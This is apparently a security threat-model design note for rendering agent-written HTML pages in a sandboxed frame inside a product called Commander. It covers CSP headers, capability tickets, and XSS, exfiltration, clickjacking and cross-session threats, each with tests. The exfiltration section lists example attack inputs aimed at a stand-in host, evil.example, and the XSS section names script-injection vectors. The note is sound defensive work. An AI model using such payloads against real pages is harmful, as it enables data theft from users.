# Visual replies: threat model

A supervisor can attach an HTML page to a reply: a report with diagrams, screenshots or video. Commander shows the page inline, inside the conversation, and offers to open it in its own tab. Agent HTML is untrusted input. A model writes it, and a prompt injection can steer that model, so we assume the page is hostile.

This note covers the attack surface and the controls that hold the line. The normative Commander security rules live in the [security ADR](../../specs/2026-08-08-commander-security-architecture.md). This feature adds one route and one CSP directive to those rules and weakens nothing else.

## What the operator gets

1. The supervisor publishes a `.html` file with the `artifact` tool and attaches the artifact id to a reply with `coordination action=message attachment=<id>`. Both paths already exist.
2. Commander sees an attachment with `mime: text/html`. Below the file card it renders a frame, `<iframe sandbox="" referrerpolicy="no-referrer">`.
3. Commander asks the machine for a page ticket with a DPoP-authenticated `POST /v1/sessions/{session}/artifacts/{artifact}/page`. The machine answers with `/v1/pages/{ticket}/{artifact}`, and that URL becomes the frame's `src`.
4. Tapping the file card opens the same ticket URL in a new tab, never the raw blob URL. Both views get the same response headers.

The page can reference sibling artifacts by id, for example `<img src="art-1a2b3c4d">`. The URL is relative, so it resolves under the same ticket path. A sibling must also be attached to a reply in the same conversation. A page can also inline its images, SVG diagrams and fonts as `data:` URIs.

## Assets

| Asset | Where it lives | Who must never reach it |
| --- | --- | --- |
| DPoP device key (non-extractable) and opaque credential | Commander origin, IndexedDB | The page |
| Machine catalog and pairing state | Commander origin, IndexedDB and `localStorage` | The page |
| The operator's attention (clicks, keystrokes) | Commander's document | The page, apart from clicks inside its own frame |
| The operator's network identity (IP, read receipts) | Browser | Third-party hosts the page names |
| Other sessions' artifacts | Machine store | A ticket holder for a different session |

## Response headers on `/v1/pages/*`

The machine sets these headers on every page response, including its sub-assets. The response never passes through Commander's document.

```text
Content-Security-Policy: sandbox; default-src 'none'; img-src 'self' data:; media-src 'self' data:; style-src 'self' 'unsafe-inline'; font-src 'self' data:; base-uri 'none'; form-action 'none'; frame-ancestors <minting origin>
Content-Type: <the artifact's recorded type, never sniffed>
X-Content-Type-Options: nosniff
Referrer-Policy: no-referrer
Cache-Control: no-store
```

The route marks its response with a page policy that the machine's shared security-header layer serves in place of Commander's own. The machine's general `X-Frame-Options: DENY` is left off these responses only. An SVG sub-asset also keeps the media route's `default-src 'none'; sandbox` policy beside the page policy. `frame-ancestors` takes its place and names exactly one origin. The policy text lives in `cas-cli/src/hub/visual_page_csp.txt`. The Rust route and the browser journey's machine double both read that file, so they can't drift apart.

One response is not the stored file byte for byte. Safari gives a framed page the device's colour scheme, not Commander's, and a page without script can't be told otherwise. The frame's URL carries `?theme=light|dark`. For a whole-page request with that parameter, if the page is at most 4 MiB and its first 16 KiB declare both schemes, the route changes two things: it adds one inline `<style>` rule after the doctype, on screen only, that sets `color-scheme` on the root for `light-dark()`, and it rewrites each `@media` query in the page's own `<style>` elements that tests `prefers-color-scheme`, so that on screen it answers for that scheme and in print it stays exactly what the page wrote. Paper therefore keeps each page's own palette under either scheme. A query shape the route does not read (`or`, `not`, nesting) is left as written. Nothing added is script or an external reference, and the policy above already allows inline style. Ranged reads and sub-assets are never touched.

## Local file pages

A reply can also name an HTML file by its path on the machine. The file card frames that file from the same two routes, with a `file-…` reference in place of an artifact id, so the file's own response policy governs it. Commander's policy would otherwise apply to a `srcdoc` frame and block the file's embedded styles and `data:` media (GH #2987). The machine admits the path exactly as it does for any file card: a real `.html` file under a project write root, opened without following symlinks, at most 10 MiB of UTF-8 text.

A local file is one self-contained document, so the route is stricter than for a published page:

```text
Content-Security-Policy: sandbox; default-src 'none'; img-src data:; media-src data:; style-src 'unsafe-inline'; font-src data:; base-uri 'none'; form-action 'none'; frame-ancestors <minting origin>
Content-Type: text/html; charset=utf-8
```

The policy is the page policy without `'self'`, so the file loads nothing from the machine and nothing from any other host. Its ticket opens no sibling: any other reference under the same ticket is a 404, including one that would be a file card of its own. T1 to T4 apply unchanged, with the same residual for a link the operator clicks inside the frame.

*Proof.* `file_card_tickets_stream_documents_only_as_inert_text_and_recheck_pairing` asserts the exact headers, the sibling refusal, the refusal of a non-HTML file and of a file outside the write roots, and that revoking the device closes the page. The HUB-J22 reply paths journey frames a hostile self-contained report under the hub's real Commander policy, in the card and in Open, and reads its computed styles, inline SVG, `data:` image and two playing WebM clips while no script runs and no named URL is requested.

## Threats and controls

### T1: XSS, where the page runs script against Commander

*Attack.* `<script>`, `onerror=`, `javascript:` URLs, or SVG script try to read `document.cookie`, `localStorage` or IndexedDB, or to reach `parent.document`.

*Controls.*

- The CSP `sandbox` directive has no `allow-scripts`, so no script runs at all: inline, external, event handler or `javascript:` URL. The header applies in the frame and in a new tab alike, because it doesn't depend on Commander's `sandbox` attribute.
- `sandbox` without `allow-same-origin` gives the page an opaque origin. Even if script did run, it couldn't read the machine origin's storage, or Commander's storage when Commander is served from the machine. Commander stores no cookies by design.
- Commander adds a second, independent `sandbox=""` on the iframe. A misconfigured header still leaves the frame scriptless and opaque.
- Commander never parses, sanitizes or inserts the page markup. No agent HTML ever reaches Commander's document.

*Proof.* The journey loads a hostile page whose inline script, `onerror` handler and `javascript:` link would each leave a visible mark and try to post a message to Commander. The test asserts that no mark appears, no message arrives, and Commander's `localStorage` and IndexedDB are unchanged. A Rust test asserts the exact header on the page and on a sub-asset.

### T2: credential exfiltration, where the page sends data to another host

*Attack.* `<img src="https://evil.example/?k=…">`, CSS `background:url(https://evil…)`, `<link rel=prefetch>`, `<form action=https://evil…>`, `<meta http-equiv=refresh content="0;url=https://evil…">`, a font from a third-party host, or `<video src=https://evil…>`.

*Controls.*

- `default-src 'none'` covers everything that isn't named. `connect-src` falls back to `'none'`. Images, media, styles and fonts may only come from the machine origin (`'self'`) or `data:`. `form-action 'none'` blocks form posts, and the sandbox blocks form submission and automatic features as well.
- The page holds no secret worth exfiltrating. It's the agent's own content, and its opaque origin can't reach a DPoP key or credential.
- The ticket in the URL is a short-lived read capability. It is scoped to one session's artifacts on one machine and bound to one frame-ancestor origin. `Referrer-Policy: no-referrer` stops it from leaving in a `Referer` header, and `Cache-Control: no-store` keeps it out of shared caches.

*Proof.* The journey's hostile page names `https://evil.example` in an image, a stylesheet, a meta refresh, a form, a font and a video. The test records every request the browser makes and asserts that none of them targets `evil.example`.

*Residual.* A user who clicks a plain link inside the frame navigates that frame, and only that frame, to the link's target. In a page opened in its own tab, the same click navigates that tab. The navigation is a deliberate operator action, it is not automatic, and the target still can't reach Commander. Commander doesn't intercept the click.

### T3: clickjacking and top-window takeover

*Attack.* The page navigates `window.top` to a phishing copy of Commander, opens pop-ups, or draws a fake "Re-pair this machine" dialog over Commander. In the other direction, a third-party site frames a ticket URL, or frames Commander, to trick the operator into a click.

*Controls.*

- The sandbox omits `allow-top-navigation`, `allow-top-navigation-by-user-activation`, `allow-popups` and `allow-modals`. The page can't move `top`, open windows, or raise alerts.
- The frame is confined to its box in the thread. Its size is fixed by Commander's layout, `overflow` is clipped, and the page can't paint outside the frame.
- `frame-ancestors <minting origin>` means only the Commander origin that minted the ticket can embed the page. Any other site gets a blocked frame.
- Commander itself keeps `frame-ancestors 'none'` and `X-Frame-Options: DENY`. Its own CSP gains one directive, `frame-src 'self' https: http://127.0.0.1:*`, so that it can embed pages from a paired machine. The scheme allowance follows the same reasoning as `connect-src`: paired machines live on arbitrary hosts, and Commander only builds frame URLs from a paired machine's base URL and a ticket that machine issued.

*Proof.* The journey asserts that `top.location` and the window count are unchanged after the hostile page's top-navigation, `target=_top`, `target=_blank` and `window.open` attempts. A Rust test asserts `frame-ancestors` names exactly the minting origin and that Commander's CSP still carries `frame-ancestors 'none'`.

### T4: privilege confusion between sessions or machines

*Attack.* A page names another session's artifact id, or replays a ticket after the device is revoked.

*Controls.* The machine issues a ticket only after a DPoP `SessionRead` check on that exact session, and only for committed HTML attached to an operator reply in that session's thread. The ticket stores the session, the page artifact and the minting device's context. Every byte, page or sub-asset, goes through the shared session artifact path (`hub/artifact_proxy.rs`). That path rechecks the device's live permission on every fetch and serves only committed artifacts attached to that session's thread, within the 25 MiB cap, with Range support, and never forwards a Cloud bearer. A page is served only if it is `text/html`. A sub-asset is served only if it is `image/*`, `video/*`, `audio/*`, `font/*` or `text/css`. A ticket expires after 10 minutes and lives only in memory, so a machine restart drops it. Revoking the device closes its pages at the next fetch.

*Proof.* Rust tests cover the following. Minting without DPoP is refused. Minting for a non-HTML file, a missing file or another session's file gives 404. A second page, a sub-asset of a disallowed type, another session's file and an unknown ticket each give 404. A revoked device's page stops opening. A unit test covers expiry.

### T5: a theme's scene, where agent script runs behind Commander (cas-0625)

*Attack.* An agent-written scene runs script in a frame inside Commander's window. It tries to read or drive Commander, send data out, navigate the window away, or burn the CPU.

*Controls.* Commander frames a static hub document at `/v1/scenes/{ticket}/{id}/wrapper`, which creates one inner iframe at its literal relative sibling `scene`. No request, theme or scene content is interpolated into wrapper HTML or script. Its response CSP has `default-src 'none'`, one SHA-256-pinned bootstrap, `connect-src 'none'`, `frame-src 'self'` and `frame-ancestors` naming only the minting Commander origin. Before creating the child, the fixed bootstrap installs a second CSP with `frame-src` equal to the browser-resolved exact sibling scene URL. The policies intersect: the browser enforces this exact ticket route for child navigation, independently of Commander's unchanged visual-reply `frame-src`. A `frame-src` violation removes the inner frame. The two scene routes recheck the same ticket, theme id, MachineRead scope and live minting device; neither redirects, and every refusal is a plain 404. Direct wrapper requests require `Sec-Fetch-Dest: iframe`; the bootstrap also refuses `parent === self`, because frame-ancestors alone does not restrict top-level navigation.

*Approved ancestor exception (December 7).* Only the static trusted outer wrapper receives `sandbox="allow-scripts allow-same-origin"`. The agent-written inner frame keeps `sandbox="allow-scripts"`; its response policy's script, network and sandbox directives remain byte-for-byte the slice 1 policy. Only its `frame-ancestors` adds `'self'` so both the hub wrapper and minting Commander are admitted. No wildcard ancestors. The opaque child cannot read or navigate its parent or top, open popups, use storage or make network requests. This is essential when local Commander shares the wrapper's origin: only fixed trusted bytes ever execute with that origin. A foreign ancestor is refused by the response policy.

*Channel.* Commander transfers one endpoint of a MessageChannel to the trusted wrapper using its exact target origin. The wrapper accepts one exact versioned `{scene:"hello",version:1}` with one port from `parent` only; the response ancestor policy confines that parent to the ticket's controller origin. It removes that listener, then transfers the endpoint once to the sole opaque child. Signals and state pass directly over the entangled port; there is no child window command channel or arbitrary relay. Commander receives only exact `{scene:"pong",frames,work}` telemetry. Additional fields, invalid measures, window pongs and unrelated ports do not refresh the watchdog. The only application signals are fixed v1 `time-of-day` (one enum bucket), `merge-landed` (no extra fields) and `needs-you` (nonnegative integer count); no ids, names or free text cross. Removal closes the Commander endpoint. Hidden tabs pause and do not judge the scene; reduced motion requests one still frame. Three visible silent seconds or three over-budget beats remove the wrapper and label it "scene paused".

*Proof obligations.* `theme_scene_is_ticketed_and_served_in_a_script_only_sandbox` covers both routes, fixed wrapper bytes, the policy, direct refusal, ticket confinement and revocation. `scene-sandbox.spec.ts` exercises the actual static wrapper and full ancestor chain on same-origin local and cross-origin controllers, opaque child/parent/top restrictions, exact effective frame policy, foreign framing and direct refusal. Its same-origin sibling-ticket control removes only the exact-path meta pin while retaining HTTP `frame-src 'self'`; the receiver must then be reached. The foreign control relaxes both frame policies and must likewise reach its destination. These controls prove navigation containment; the wrapper's one-shot document port and second-load removal remain active and can independently prevent message delivery. The spec runs in the existing headless Commander journey CI shards with retries disabled. HUB-J10 runs the real Commander bundle: parsing navigation followed by a spin, own-load-handler navigation, post-hello navigation and forged window/port telemetry; the foreign receiver must hear nothing and silent frames must disappear. Its merge-cat fixture reacts to the real status producer and is captured, pauses while hidden and stills under reduced motion. `scene-layer.test.ts` and `theme.test.ts` cover the fixed schemas, endpoint closure, count validation, monotonic/deduplicated bounded merge receipts and reverse look transitions. Execution receipts belong to the exact delivery tip; implementation alone is not a browser proof.

*Residual.* The pre-hello self-navigation boundary is closed by the wrapper's effective `frame-src`, rather than a nonce or document-identity guess. Query/fragment variations of the authorized scene route still resolve only to that same ticketed stored scene; there are no route redirects. A compromised trusted wrapper or hub is outside this untrusted-scene model. CPU enforcement remains cooperative telemetry plus the silence watchdog; hidden time is not judged. Browser proof of the changed boundary remains required before delivery is accepted.

## Limits, stated plainly

- No script in a visual reply, ever, in this version (a theme's scene is the one exception, T5). That means no interactive charts. A diagram reaches the page as SVG, either inline or as a sibling artifact. Allowing scripts would need a separate review covering self-navigation exfiltration and a dedicated origin.
- Agent-published video and audio files can't upload to Cloud yet, because the upload type list excludes them; a separate follow-up owns that change. For now a page carries video inline as a `data:` URI, within the 25 MiB artifact cap.
- The hosted Commander origin (`hub.petrastella.io`) sets its CSP outside this repository. It needs the same `frame-src` amendment before inline pages render there. Until then, a hosted Commander still opens the page in a tab.
- The machine fetches pages server-side from the committed Cloud copy, through the same session artifact path that inline media uses. A page that never reached Cloud can't render, and the card says why, exactly as it does for any other file.
